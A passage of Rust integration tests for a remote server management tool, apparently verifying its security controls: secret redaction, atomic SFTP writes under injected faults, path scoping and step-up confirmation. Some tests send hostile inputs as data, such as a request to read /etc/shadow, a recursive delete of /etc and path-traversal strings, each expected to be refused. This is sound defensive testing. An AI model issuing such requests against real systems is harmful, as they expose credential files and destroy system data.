    assert!(dl_body.contains("[REDACTED]"));
    assert!(!dl_body.contains("LogSecret77"));

    // Time-range download rejects reversed time window and sensitive paths
    let dl_bad_range = sess
        .post("/api/servers/prod-ops-01/logs/download")
        .json(&serde_json::json!({
            "kind": "journal",
            "target": "nginx",
            "since": "2026-12-19 18:00:00",
            "until": "2026-12-19 17:00:00"
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(dl_bad_range.status(), reqwest::StatusCode::BAD_REQUEST);

    let dl_bad_path = sess
        .post("/api/servers/prod-ops-01/logs/download")
        .json(&serde_json::json!({
            "kind": "file",
            "target": "/etc/shadow",
            "since": "2026-12-19 15:00:00",
            "until": "2026-12-19 17:00:00"
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(dl_bad_path.status(), reqwest::StatusCode::FORBIDDEN);

    // Local daemon log time-range export validates reversed range and succeeds on valid range
    let local_bad = sess
        .post("/api/logs/export")
        .json(&serde_json::json!({
            "since": "2026-12-20T14:00:00Z",
            "until": "2026-12-20T13:00:00Z"
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(local_bad.status(), reqwest::StatusCode::BAD_REQUEST);

    let local_ok = sess
        .post("/api/logs/export")
        .json(&serde_json::json!({
            "since": "2026-12-20T00:00:00Z",
            "until": "2026-12-20T23:59:59Z"
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(local_ok.status(), reqwest::StatusCode::OK);
    assert!(local_ok.headers().contains_key("x-mavltbackup-lines"));

    // Remote content search (grep): redacts inline passwords, filters /etc/shadow, rejects '/'
    let grep_ok: serde_json::Value = sess
        .post("/api/files/grep")
        .json(&serde_json::json!({
            "server_id": "prod-ops-01",
            "base_path": "/ops_demo",
            "query": "hello-mavlt"
        }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let gmatches = grep_ok["matches"].as_array().unwrap();
    assert_eq!(
        gmatches.len(),
        1,
        "sensitive /etc/shadow line must be filtered out"
    );
    assert_eq!(gmatches[0]["path"], "/ops_demo/run_backup.sh");
    assert!(gmatches[0]["snippet"]
        .as_str()
        .unwrap()
        .contains("-p[REDACTED]"));
    assert!(!gmatches[0]["snippet"]
        .as_str()
        .unwrap()
        .contains("GrepSecret88"));

    let grep_root = sess
        .post("/api/files/grep")
        .json(&serde_json::json!({
            "server_id": "prod-ops-01",
            "base_path": "/",
            "query": "root"
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(grep_root.status(), reqwest::StatusCode::BAD_REQUEST);

    // Batch chmod updates multiple files and blocks critical OS path /etc with 403
    let bchmod_ok: serde_json::Value = sess
        .confirmed(
            sess.post("/api/files/batch-chmod")
                .json(&serde_json::json!({
                    "server_id": "prod-ops-01",
                    "paths": ["/ops_demo/deep.txt", "/ops_demo/run_backup.sh"],
                    "mode": "0755"
                })),
        )
        .await
        .json()
        .await
        .unwrap();
    assert_eq!(bchmod_ok["succeeded"].as_array().unwrap().len(), 2);
    assert_eq!(bchmod_ok["failed"].as_array().unwrap().len(), 0);

    let bchmod_bad = sess
        .post("/api/files/batch-chmod")
        .json(&serde_json::json!({
            "server_id": "prod-ops-01",
            "paths": ["/etc"],
            "mode": "0777"
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(bchmod_bad.status(), reqwest::StatusCode::FORBIDDEN);

    // Streaming folder/multi-item .tar.gz download
    let arch_resp = sess
        .post("/api/files/download-archive")
        .json(&serde_json::json!({
            "server_id": "prod-ops-01",
            "parent_dir": "/ops_demo",
            "names": ["deep.txt", "run_backup.sh"]
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(arch_resp.status(), reqwest::StatusCode::OK);
    assert_eq!(
        arch_resp
            .headers()
            .get("content-type")
            .unwrap()
            .to_str()
            .unwrap(),
        "application/gzip"
    );
    assert!(arch_resp
        .headers()
        .get("content-disposition")
        .unwrap()
        .to_str()
        .unwrap()
        .contains("ops_demo-2-items.tar.gz"));
    let arch_bytes = arch_resp.bytes().await.unwrap();
    assert!(arch_bytes.starts_with(b"\x1f\x8b\x08\x00mock-tar-gz-stream"));

    // Remote delete master switch defaults to FALSE (blocked with 403 Forbidden even on normal dirs!)
    let locked_del = sess
        .post("/api/files/delete")
        .json(&serde_json::json!({ "server_id": "prod-ops-01", "path": "/ops_demo/deep.txt", "recursive": false }))
        .send()
        .await
        .unwrap();
    assert_eq!(
        locked_del.status(),
        reqwest::StatusCode::FORBIDDEN,
        "remote delete must be blocked when master switch is OFF by default"
    );

    let locked_batch = sess
        .post("/api/files/batch-delete")
        .json(&serde_json::json!({
            "server_id": "prod-ops-01",
            "paths": ["/ops_demo/deep.txt"],
            "recursive": true
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(locked_batch.status(), reqwest::StatusCode::FORBIDDEN);

    // Explicitly unlock remote delete master switch via /api/settings/security (requires step-up!)
    let unlock_r: serde_json::Value = sess
        .confirmed(
            sess.post("/api/settings/security")
                .json(&serde_json::json!({ "allow_remote_delete": true })),
        )
        .await
        .json()
        .await
        .unwrap();
    assert_eq!(unlock_r["allow_remote_delete"], true);

    // Even when unlocked, critical system directory /etc is STILL permanently blocked (403 Forbidden)
    let bad_del = sess
        .post("/api/files/delete")
        .json(&serde_json::json!({ "server_id": "prod-ops-01", "path": "/etc", "recursive": true }))
        .send()
        .await
        .unwrap();
    assert_eq!(bad_del.status(), reqwest::StatusCode::FORBIDDEN);

    let bad_batch = sess
        .post("/api/files/batch-delete")
        .json(&serde_json::json!({
            "server_id": "prod-ops-01",
            "paths": ["/ops_demo/deep.txt", "/etc"],
            "recursive": true
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(bad_batch.status(), reqwest::StatusCode::FORBIDDEN);

    // Recursive delete of /ops_demo succeeds once master switch is unlocked + step-up verified
    let del_r: serde_json::Value = sess.confirmed(sess
        .post("/api/files/delete")
        .json(&serde_json::json!({ "server_id": "prod-ops-01", "path": "/ops_demo", "recursive": true }))
    ).await
        .json()
        .await
        .unwrap();
    assert_eq!(del_r["deleted_count"], 5);
    assert!(!remote_root.join("ops_demo").exists());

    // Re-lock master switch and verify overview reflects locked state
    let relock_r: serde_json::Value = sess
        .post("/api/settings/security")
        .json(&serde_json::json!({ "allow_remote_delete": false }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(relock_r["allow_remote_delete"], false);

    // Delete managed server immediately invalidates SSH session pool (security hygiene)
    let del_srv = sess
        .confirmed(
            sess.delete("/api/servers/prod-ops-01")
                .query(&[("config_hash", list_r[0]["config_hash"].as_str().unwrap())]),
        )
        .await;
    assert_eq!(del_srv.status(), reqwest::StatusCode::OK);

    let ov2: serde_json::Value = sess
        .get("/api/overview")
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(
        ov2["ssh_pool_active"], 0,
        "pool must be purged when server is deleted"
    );

    web_srv.abort();
    ssh_srv.abort();
}

// ---------------------------------------------------------------------------
// P1-05: Atomic remote write/upload protects original file + no blind pool replay
// ---------------------------------------------------------------------------
#[tokio::test]
async fn test_atomic_remote_write_upload_and_no_blind_pool_replay() {
    let tmp = TempDir::new().unwrap();
    let remote_root = tmp.path().join("remote");
    fs::create_dir_all(remote_root.join("ops")).unwrap();
    let target_file = remote_root.join("ops/app.conf");
    let orig_bytes = b"ORIGINAL-CONF-BYTES-v1\n";
    fs::write(&target_file, orig_bytes).unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(&target_file, fs::Permissions::from_mode(0o640)).unwrap();
    }

    let faults = SftpFaultConfig::default();
    let (ssh_port, ssh_srv) = spawn_test_ssh_server_with_faults(
        remote_root.clone(),
        MockAuthPolicy {
            expected_user: "ops".into(),
            expected_password: Some("ops-pass".into()),
            expected_pubkey_openssh: None,
            allow_direct_tcpip: false,
        },
        deterministic_ed25519(51),
        0,
        Arc::new(AtomicUsize::new(0)),
        faults.clone(),
    )
    .await;

    let (mut cfg, db, secrets, verifier, runner) = build_test_harness(tmp.path());
    secrets
        .set("p105-pass", &SecretString::new("ops-pass"), true)
        .unwrap();
    db.upsert_secret_binding("p105-pass", "ops", &[]).unwrap();
    cfg.servers.push(ServerConfig {
        id: "srv-p105".into(),
        name: "P105 Test Node".into(),
        os: mavltbackup::config::RemoteOs::Linux,
        access_mode: mavltbackup::config::ServerAccessMode::Ssh,
        group: Some("Test".into()),
        tags: vec![],
        notes: None,
        default_path: Some("/ops".into()),
        rdp_port: 3389,
        rdp_target_host: None,
        rdp_domain: None,
        rdp_username: None,
        rdp_password_ref: None,
        rdp_tls_fingerprint: None,
        rdp_shared_dir: None,
        ssh: SshConfig {
            host: "127.0.0.1".into(),
            port: ssh_port,
            username: "ops".into(),
            auth_method: AuthMethod::Password,
            private_key_path: None,
            passphrase_ref: None,
            password_ref: Some("vault:p105-pass".into()),
            host_key_policy: Some(HostKeyPolicy::Tofu),
            connect_timeout_secs: 10,
            io_timeout_secs: 10,
            keepalive_interval_secs: 15,
            jump_host: None,
        },
        capabilities: ServerCapabilities {
            allow_diagnostics: true,
            allow_file_write: true,
            allow_file_delete: false,
            allow_remote_exec: false,
            allow_rdp: false,
            allowed_paths: vec![],
        },
    });
    cfg.security.step_up_on_file_write = true;
    let cfg_path = tmp.path().join("cfg_p105.toml");
    cfg.save_atomic(&cfg_path).unwrap();

    let (base, web_srv, _, _, security) = spawn_test_web_server(
        cfg_path,
        cfg.clone(),
        db,
        secrets.clone(),
        verifier.clone(),
        runner,
        Some(TEST_ADMIN_PWD),
    )
    .await;
    let sess = TestWebSession::login(&base, "page-p105", TEST_ADMIN_PWD).await;

    let helper_has_no_tmp = |dir: &Path| {
        fs::read_dir(dir).unwrap().flatten().all(|e| {
            !e.file_name()
                .to_string_lossy()
                .contains(".mavltbackup.tmp.")
        })
    };

    // 1. Mid-write failure before commit -> MUST fail AND keep original bytes intact!
    *faults.fail_write_after_bytes.lock().unwrap() = Some(5);
    let r_mid = sess
        .confirmed(sess.post("/api/files/write").json(&serde_json::json!({
            "server_id": "srv-p105",
            "path": "/ops/app.conf",
            "content": "CORRUPTED-HALF-WRITE-PAYLOAD",
            "make_executable": false
        })))
        .await;
    assert!(!r_mid.status().is_success(), "mid-write fault must fail");
    assert_eq!(
        fs::read(&target_file).unwrap(),
        orig_bytes,
        "original file bytes must remain untouched after mid-write failure"
    );
    assert!(
        helper_has_no_tmp(&remote_root.join("ops")),
        "temp file must be cleaned up"
    );
    *faults.fail_write_after_bytes.lock().unwrap() = None;

    // 2. Streaming upload mid-stream error & oversize -> MUST preserve original file untouched!
    {
        let conn = mavltbackup::ssh::client::connect_sftp(
            &cfg.servers[0].ssh,
            HostKeyPolicy::Tofu,
            None,
            &verifier,
            &secrets,
        )
        .await
        .unwrap();
        let failing_stream = futures::stream::iter(vec![
            Ok::<axum::body::Bytes, &'static str>(axum::body::Bytes::from_static(b"partial-chunk")),
            Err("simulated client disconnect"),
        ]);
        let res_stream_err = mavltbackup::ssh::sftp_ops::upload_file_stream(
            &conn.sftp,
            "/ops",
            "app.conf",
            failing_stream,
            conn.io_timeout,
        )
        .await;
        assert!(
            res_stream_err.is_err(),
            "aborted upload stream must return Err"
        );
        assert_eq!(
            fs::read(&target_file).unwrap(),
            orig_bytes,
            "original file must remain intact after aborted streaming upload"
        );
        assert!(helper_has_no_tmp(&remote_root.join("ops")));

        // Oversize upload (> MAX_UPLOAD_BYTES) must fail AND preserve original file!
        let big_chunk = axum::body::Bytes::from(vec![b'X'; 4 * 1024 * 1024]);
        let over_chunks =
            (0..18).map(move |_| Ok::<axum::body::Bytes, &'static str>(big_chunk.clone()));
        let res_over = mavltbackup::ssh::sftp_ops::upload_file_stream(
            &conn.sftp,
            "/ops",
            "app.conf",
            futures::stream::iter(over_chunks),
            conn.io_timeout,
        )
        .await;
        assert!(res_over.is_err(), "oversize upload must fail");
        assert_eq!(
            fs::read(&target_file).unwrap(),
            orig_bytes,
            "original file must remain intact after oversize upload"
        );
        assert!(helper_has_no_tmp(&remote_root.join("ops")));
        conn.close().await;
    }

    // 3. Flush / close failure -> MUST fail AND keep original bytes intact!
    faults.fail_flush_or_close.store(true, Ordering::SeqCst);
    let r_flush = sess
        .confirmed(sess.post("/api/files/write").json(&serde_json::json!({
            "server_id": "srv-p105",
            "path": "/ops/app.conf",
            "content": "UNFLUSHED-PAYLOAD",
            "make_executable": false
        })))
        .await;
    assert!(
        !r_flush.status().is_success(),
        "flush/close failure must return error"
    );
    assert_eq!(
        fs::read(&target_file).unwrap(),
        orig_bytes,
        "original file must remain intact after flush/close failure"
    );
    assert!(helper_has_no_tmp(&remote_root.join("ops")));
    faults.fail_flush_or_close.store(false, Ordering::SeqCst);

    // 4. Server rejects rename (or SFTP v3 without posix-rename rejects overwrite) -> MUST preserve original!
    faults.reject_rename.store(true, Ordering::SeqCst);
    let r_rej = sess
        .confirmed(sess.post("/api/files/write").json(&serde_json::json!({
            "server_id": "srv-p105",
            "path": "/ops/app.conf",
            "content": "REJECTED-RENAME-PAYLOAD",
            "make_executable": false
        })))
        .await;
    assert!(
        !r_rej.status().is_success(),
        "rename rejection must return error"
    );
    assert_eq!(
        fs::read(&target_file).unwrap(),
        orig_bytes,
        "original file must remain intact when server rejects rename"
    );
    assert!(helper_has_no_tmp(&remote_root.join("ops")));
    faults.reject_rename.store(false, Ordering::SeqCst);

    // Also test SFTP v3 server without posix-rename@openssh.com rejecting overwrite of existing file
    faults.advertise_posix_rename.store(false, Ordering::SeqCst);
    {
        let conn = mavltbackup::ssh::client::connect_sftp(
            &cfg.servers[0].ssh,
            HostKeyPolicy::Tofu,
            None,
            &verifier,
            &secrets,
        )
        .await
        .unwrap();
        let res_no_posix = mavltbackup::ssh::sftp_ops::write_text_file(
            &conn.sftp,
            "/ops/app.conf",
            "NO-POSIX-OVERWRITE",
            false,
            conn.io_timeout,
        )
        .await;
        assert!(
            res_no_posix.is_err(),
            "server without safe atomic overwrite must fail cleanly"
        );
        assert_eq!(fs::read(&target_file).unwrap(), orig_bytes);
        assert!(helper_has_no_tmp(&remote_root.join("ops")));
        conn.close().await;
    }
    faults.advertise_posix_rename.store(true, Ordering::SeqCst);

    // 5. Normal edit preserves existing mode (0640) and writes exact new content; new .sh gets 0755
    let r_ok = sess
        .confirmed(sess.post("/api/files/write").json(&serde_json::json!({
            "server_id": "srv-p105",
            "path": "/ops/app.conf",
            "content": "UPDATED-CONF-v2\n",
            "make_executable": false
        })))
        .await;
    assert_eq!(r_ok.status(), reqwest::StatusCode::OK);
    assert_eq!(fs::read(&target_file).unwrap(), b"UPDATED-CONF-v2\n");
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = fs::metadata(&target_file).unwrap().permissions().mode() & 0o7777;
        assert_eq!(
            mode, 0o640,
            "overwriting existing file must preserve 0640 permissions"
        );
    }

    let r_sh = sess
        .confirmed(sess.post("/api/files/write").json(&serde_json::json!({
            "server_id": "srv-p105",
            "path": "/ops/deploy.sh",
            "content": "#!/bin/sh\necho ok\n",
            "make_executable": false
        })))
        .await;
    assert_eq!(r_sh.status(), reqwest::StatusCode::OK);
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = fs::metadata(remote_root.join("ops/deploy.sh"))
            .unwrap()
            .permissions()
            .mode()
            & 0o7777;
        assert_eq!(mode, 0o755, "new .sh script must have 0755 permissions");
    }

    // 6. Connection drops IMMEDIATELY AFTER atomic rename commit (unknown outcome):
    //    Pool MUST NOT blindly replay the write (write_open_count delta == 1),
    //    and handler must inspect remote state to verify actual outcome!
    let opens_before = faults.write_open_count.load(Ordering::SeqCst);
    faults.drop_after_commit_once.store(true, Ordering::SeqCst);
    let r_drop = sess
        .confirmed(sess.post("/api/files/write").json(&serde_json::json!({
            "server_id": "srv-p105",
            "path": "/ops/app.conf",
            "content": "COMMITTED-BEFORE-DROP-v3\n",
            "make_executable": false
        })))
        .await;
    let opens_after = faults.write_open_count.load(Ordering::SeqCst);
    assert_eq!(
        opens_after - opens_before,
        1,
        "connection pool MUST NOT blindly replay a write operation after commit-time disconnect"
    );
    assert_eq!(
        r_drop.status(),
        reqwest::StatusCode::OK,
        "after verifying remote state matches committed payload, handler should reconcile cleanly"
    );
    assert_eq!(
        fs::read(&target_file).unwrap(),
        b"COMMITTED-BEFORE-DROP-v3\n"
    );

    // A real lock between the SSH lease and atomic rename must preserve the original.
    let pending_write = sess.post("/api/files/write").json(&serde_json::json!({
        "server_id":"srv-p105", "path":"/ops/app.conf", "content":"must-never-commit",
    }));
    let challenge = pending_write.try_clone().unwrap().send().await.unwrap();
    let proof = sess.step_up_from_403(TEST_ADMIN_PWD, challenge).await;
    let (gate, entered) = SftpHoldGate::new("", Duration::from_secs(10));
    *faults.before_commit_gate.lock().unwrap() = Some(gate.clone());
    let pending = tokio::spawn(pending_write.header("X-MavltBackup-StepUp", proof).send());
    tokio::time::timeout(Duration::from_secs(3), entered)
        .await
        .unwrap()
        .unwrap();
    security.revoke_all_sessions();
    gate.release();
    let refused = pending.await.unwrap().unwrap();
    assert!(!refused.status().is_success());
    assert!(helper_has_no_tmp(&remote_root.join("ops")));
    assert_eq!(
        fs::read(&target_file).unwrap(),
        b"COMMITTED-BEFORE-DROP-v3\n"
    );

    web_srv.abort();
    ssh_srv.abort();
}

#[tokio::test]
async fn test_draft_steps_scoped_bounded_read_only_and_lock() {
    use reqwest::StatusCode as Http;
    use serde_json::{json, Value};
    const BROWSE: &str = "/api/servers/browse-remote-draft";
    const TEST: &str = "/api/servers/test-ssh-draft";
    let tmp = TempDir::new().unwrap();
    let root = tmp.path().join("remote");
    for d in [
        "app/empty",
        "app/unreadable",
        "app/held",
        "app2",
        "log",
        "app/large",
    ] {
        fs::create_dir_all(root.join(d)).unwrap();
    }
    for n in 0..201 {
        fs::create_dir(root.join(format!("app/large/{n}"))).unwrap();
    }
    fs::write(root.join("app/only-file"), "test-content").unwrap();
    let (gate, entered) = SftpHoldGate::new("/app/held", Duration::from_secs(10));
    let faults = SftpFaultConfig {
        directory_gate: Some(gate.clone()),
        ..Default::default()
    };
    let commands = Arc::new(AtomicUsize::new(0));
    let (port, ssh_server) = spawn_test_ssh_server_with_faults(
        root.clone(),
        MockAuthPolicy {
            expected_user: "ops-reader".into(),
            expected_password: Some("fixture-only".into()),
            expected_pubkey_openssh: None,
            allow_direct_tcpip: false,
        },
        deterministic_ed25519(96),
        0,
        commands.clone(),
        faults.clone(),
    )
    .await;

    let (mut cfg, db, secrets, verifier, runner) = build_test_harness(tmp.path());
    let key = mavltbackup::ssh::client::probe_host_key("127.0.0.1", port, 5, &verifier)
        .await
        .unwrap();
    verifier
        .record_trusted(
            &key.host,
            key.port,
            &key.key_type,
            &key.public_key_b64,
            &key.fingerprint_sha256,
        )
        .unwrap();
    secrets
        .set("reader", &SecretString::new("fixture-only"), true)
        .unwrap();
    db.upsert_secret_binding("reader", "ops", &[format!("127.0.0.1:{port}")])
        .unwrap();
    let mut draft = json!({
        "id":"restricted", "name":"Restricted",
        "ssh":{"host":"127.0.0.1","port":port,"username":"ops-reader","auth_method":"password",
               "password_ref":"vault:reader","host_key_policy":"strict"},
        "capabilities":{"allowed_paths":["/app","/log"]},
        "default_path":"/app"
    });
    let server: ServerConfig = serde_json::from_value(draft.clone()).unwrap();
    draft["config_hash"] = mavltbackup::config::server_config_hash(&server).into();
    cfg.servers.push(server);
    let path = tmp.path().join("c4.toml");
    cfg.save_atomic(&path).unwrap();
    let before = fs::read(&path).unwrap();
    let (base, web, _, _, security) = spawn_test_web_server(
        path.clone(),
        cfg,
        db.clone(),
        secrets.clone(),
        verifier,
        runner,
        Some(TEST_ADMIN_PWD),
    )
    .await;
    let sess = TestWebSession::login(&base, "c4-test-reader", TEST_ADMIN_PWD).await;
    let anonymous = sess
        .client
        .post(format!("{base}{BROWSE}"))
        .header("Origin", &base)
        .header("X-MavltBackup-Token", &sess.csrf)
        .header("X-MavltBackup-Page-Id", &sess.page_id)
        .json(&draft)
        .send()
        .await
        .unwrap();
    assert_eq!(anonymous.status(), Http::UNAUTHORIZED);
    let mut invalid = draft.clone();
    invalid["ssh"]["username"] = "other-account".into();
    for route in [TEST, BROWSE] {
        let response = sess.post(route).json(&invalid).send().await.unwrap();
        assert_eq!(response.status(), Http::FORBIDDEN);
        let body: Value = response.json().await.unwrap();
        assert_eq!(body["code"], "identity_changed");
        assert_eq!(body["steps"][0]["status"], "failed");
        assert!(body["directories"].is_null());
    }
    assert_eq!(faults.auth_count.load(Ordering::SeqCst), 0);
    draft["default_path"] = "/app/unreadable".into();
    let failed = sess.post(TEST).json(&draft).send().await.unwrap();
    assert_eq!(failed.status(), Http::BAD_GATEWAY);
    let failed: Value = failed.json().await.unwrap();
    assert_eq!(failed["steps"][1]["status"], "skipped");
    assert_eq!(failed["steps"][6]["status"], "success");
    assert_eq!(failed["steps"][7]["status"], "success");
    assert_eq!(failed["steps"][8]["error_code"], "default_path_invalid");
    assert!(!failed.to_string().contains("fixture-only"));
    draft["default_path"] = "/app/empty".into();
    let retry = sess.post(TEST).json(&draft).send().await.unwrap();
    assert_eq!(retry.status(), Http::OK);
    // Clearing draft restrictions cannot widen the server's previously approved scope.
    draft["capabilities"]["allowed_paths"] = json!([]);
    let roots: Value = sess
        .post(BROWSE)
        .json(&draft)
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(roots["virtual_roots"], true);
    assert_eq!(roots["allowed_roots"], json!(["/app", "/log"]));
    for (requested, parent, len, truncated) in [
        ("/app", Value::Null, 4, false),
        ("/app/empty", json!("/app"), 0, false),
        ("/app/large", json!("/app"), 200, true),
    ] {
        draft["path"] = requested.into();
        let payload: Value = sess
            .post(BROWSE)
            .json(&draft)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(payload["current_path"], requested, "{payload}");
        assert_eq!(payload["parent"], parent);
        assert_eq!(payload["directories"].as_array().unwrap().len(), len);
        assert_eq!(payload["truncated"], truncated);
        assert!(!payload.to_string().contains("only-file"));
    }
    for forbidden in [
        "/app2",
        "/app/only-file",
        "/app/escape",
        "/app/missing",
        "~",
        "/",
        "/app/../app2",
    ] {
        draft["path"] = forbidden.into();
        for route in [BROWSE, "/api/files/list"] {
            let body = if route == BROWSE {
                draft.clone()
            } else {
                json!({"server_id":"restricted","path":forbidden})
            };
            let denied = sess.post(route).json(&body).send().await.unwrap();
            assert_eq!(denied.status(), Http::FORBIDDEN, "{route} {forbidden}");
            let payload: Value = denied.json().await.unwrap();
            assert!(payload.get("entries").is_none() && payload.get("directories").is_none());
        }
    }
    draft["capabilities"]["allowed_paths"] = json!(["/app/escape"]);
    draft["path"] = "".into();
    let escaped = sess.post(BROWSE).json(&draft).send().await.unwrap();
    assert_eq!(escaped.status(), Http::FORBIDDEN);
    draft["capabilities"]["allowed_paths"] = json!(["/app/held"]);
    let pending = tokio::spawn(sess.post(BROWSE).json(&draft).send());
    tokio::time::timeout(Duration::from_secs(3), entered)
        .await
        .unwrap()
        .unwrap();
    security.revoke_all_sessions();
    let cancelled = tokio::time::timeout(Duration::from_secs(2), pending)
        .await
        .unwrap()
        .unwrap()
        .unwrap();
    gate.release();
    assert_eq!(cancelled.status(), Http::UNAUTHORIZED);
    assert!(!cancelled.text().await.unwrap().contains("directories"));
    assert_eq!(commands.load(Ordering::SeqCst), 0);
    assert_eq!(faults.write_open_count.load(Ordering::SeqCst), 0);
    assert_eq!(fs::read(&path).unwrap(), before);
    assert_eq!(secrets.list_vault_keys().unwrap(), ["reader"]);
    assert_eq!(db.list_known_hosts().unwrap().len(), 1);
    web.abort();
    ssh_server.abort();
}

#[tokio::test]
async fn test_bound_changes_failure_rollback_and_concurrent_server_versions() {
    use reqwest::StatusCode as Http;
    use serde_json::{json, Value};
    let tmp = TempDir::new().unwrap();
    let path = tmp.path().join("ops.toml");
    let (cfg, db, secrets, verifier, runner) = build_test_harness(tmp.path());
    cfg.save_atomic(&path).unwrap();
    let (base, web, config, _, _) = spawn_test_web_server(
        path.clone(),
        cfg,
        db.clone(),
        secrets.clone(),
        verifier,
        runner,
        Some(TEST_ADMIN_PWD),
    )
    .await;
    let sess = TestWebSession::login(&base, "b567-ops-test", TEST_ADMIN_PWD).await;
    let mut draft = json!({
        "id":"office", "name":"Office",
        "ssh":{"host":"127.0.0.1","port":1,"username":"ops-test","auth_method":"password"},
        "inline_password":"test-only-password"
    });
    let save = |body: &Value| sess.post("/api/servers").json(body);
    assert_eq!(save(&draft).send().await.unwrap().status(), Http::CONFLICT);
    draft["config_hash"] = "new".into();
    // Inherit the fixture's default TOFU policy: an unknown endpoint cannot be saved.
    let rejected = save(&draft).send().await.unwrap();
    assert_eq!(rejected.status(), Http::FORBIDDEN);
    assert_eq!(
        rejected.json::<Value>().await.unwrap()["code"],
        "strict_required"
    );
    draft["ssh"]["host_key_policy"] = "strict".into();
    let accepted = sess.confirmed(save(&draft)).await;
    assert_eq!(accepted.status(), Http::OK);
    let server = config.read().unwrap().servers[0].clone();
    let old_ref = server.ssh.password_ref.as_deref().unwrap();
    let mut edit = serde_json::to_value(&server).unwrap();
    let hash = mavltbackup::config::server_config_hash(&server);
    edit["config_hash"] = hash.clone().into();
    let delete = || sess.delete("/api/servers/office");
    assert_eq!(delete().send().await.unwrap().status(), Http::CONFLICT);
    let target = delete().query(&[("config_hash", &hash)]);
    let proof = sess
        .step_up_from_403(
            TEST_ADMIN_PWD,
            target.try_clone().unwrap().send().await.unwrap(),
        )
        .await;
    let mut other = edit.clone();
    edit["name"] = "First".into();
    other["name"] = "Second".into();
    let (one, two) = tokio::join!(save(&edit).send(), save(&other).send());
    let mut statuses = [one.unwrap().status(), two.unwrap().status()];
    statuses.sort();
    assert_eq!(statuses, [Http::OK, Http::CONFLICT]);
    let stale = target
        .header("X-MavltBackup-StepUp", proof)
        .send()
        .await
        .unwrap();
    assert_eq!(stale.status(), Http::CONFLICT);
    let current = config.read().unwrap().servers[0].clone();
    let before = fs::read(&path).unwrap();
    let keys = secrets.list_vault_keys().unwrap();
    let bindings = db.list_secret_bindings().unwrap().len();
    let baseline = db.get_schema_meta("approved_config_baseline_json").unwrap();
    let mut change = serde_json::to_value(&current).unwrap();
    change["config_hash"] = mavltbackup::config::server_config_hash(&current).into();
    change["ssh"]["password_ref"] = Value::Null;
    change["inline_password"] = "fresh-test-only".into();
    let conn = rusqlite::Connection::open(tmp.path().join("mavltbackup.db")).unwrap();
    conn.execute_batch("CREATE TRIGGER block_baseline BEFORE UPDATE ON schema_meta
        WHEN NEW.key='approved_config_baseline_json' BEGIN SELECT RAISE(ABORT, 'simulated disk failure'); END;").unwrap();
    assert_eq!(
        sess.confirmed(save(&change)).await.status(),
        Http::INTERNAL_SERVER_ERROR
    );
    assert_eq!(fs::read(&path).unwrap(), before);
    assert_eq!(
        db.get_schema_meta("approved_config_baseline_json").unwrap(),
        baseline
    );
    assert_eq!(secrets.list_vault_keys().unwrap(), keys);
    assert_eq!(db.list_secret_bindings().unwrap().len(), bindings);
    assert_eq!(
        secrets.resolve(old_ref).unwrap().expose(),
        "test-only-password"
    );
    assert_eq!(
        config.read().unwrap().servers[0].ssh.password_ref,
        server.ssh.password_ref
    );
    let secret =
        json!({"name":"new-test-key","purpose":"ops","value":"test-value","prefer_vault":true});
    let policy = json!({"allow_remote_delete":true});
    for (route, original, field, altered) in [
        ("/api/secrets", &secret, "value", json!("other")),
        ("/api/secrets", &secret, "prefer_vault", json!(false)),
        (
            "/api/settings/security",
            &policy,
            "allow_remote_exec",
            json!(true),
        ),
    ] {
        let challenge = sess.post(route).json(original).send().await.unwrap();
        let proof = sess.step_up_from_403(TEST_ADMIN_PWD, challenge).await;
        let mut changed = original.clone();
        changed[field] = altered;
        let rejected = sess
            .post(route)
            .header("X-MavltBackup-StepUp", proof)
            .json(&changed)
            .send()
            .await
            .unwrap();
        assert_eq!(rejected.status(), Http::FORBIDDEN);
        assert!(!rejected.text().await.unwrap().contains("test-value"));
    }
    assert_eq!(secrets.list_vault_keys().unwrap(), keys);
    assert!(!config.read().unwrap().security.allow_remote_delete);
    assert!(!config.read().unwrap().security.allow_remote_exec);

    // Two confirmations for the same name must not apply to a later revision,
    // even when the replacement uses the same storage backend and purpose.
    let put = || sess.post("/api/secrets").json(&secret);
    let remove = || sess.delete("/api/secrets/new-test-key");
    assert_eq!(sess.confirmed(put()).await.status(), Http::OK);
    let set_proof = sess
        .step_up_from_403(TEST_ADMIN_PWD, put().send().await.unwrap())
        .await;
    let del_proof = sess
        .step_up_from_403(TEST_ADMIN_PWD, remove().send().await.unwrap())
        .await;
    let mut replacement = secret.clone();
    replacement["value"] = json!("newer-test-value");
    let updated = sess
        .confirmed(sess.post("/api/secrets").json(&replacement))
        .await;
    assert_eq!(updated.status(), Http::OK);
    for (request, token) in [(put(), set_proof), (remove(), del_proof)] {
        let stale = request
            .header("X-MavltBackup-StepUp", token)
            .send()
            .await
            .unwrap();
        assert_eq!(stale.status(), Http::FORBIDDEN);
        assert!(!stale.text().await.unwrap().contains("test-value"));
        assert_eq!(
            secrets.resolve("vault:new-test-key").unwrap().expose(),
            "newer-test-value"
        );
    }
    web.abort();
}

#[cfg(unix)]
#[tokio::test]
async fn test_sftp_safety_no_clobber_and_symlink_escape_blocked() {
    use reqwest::StatusCode as Http;
    use serde_json::{json, Value};

    let tmp = TempDir::new().unwrap();
    let remote_root = tmp.path().join("remote");
    fs::create_dir_all(remote_root.join("ops/sub")).unwrap();
    fs::create_dir_all(remote_root.join("secret")).unwrap();
    fs::write(remote_root.join("ops/a.txt"), b"alpha").unwrap();
    fs::write(remote_root.join("ops/b.txt"), b"beta").unwrap();
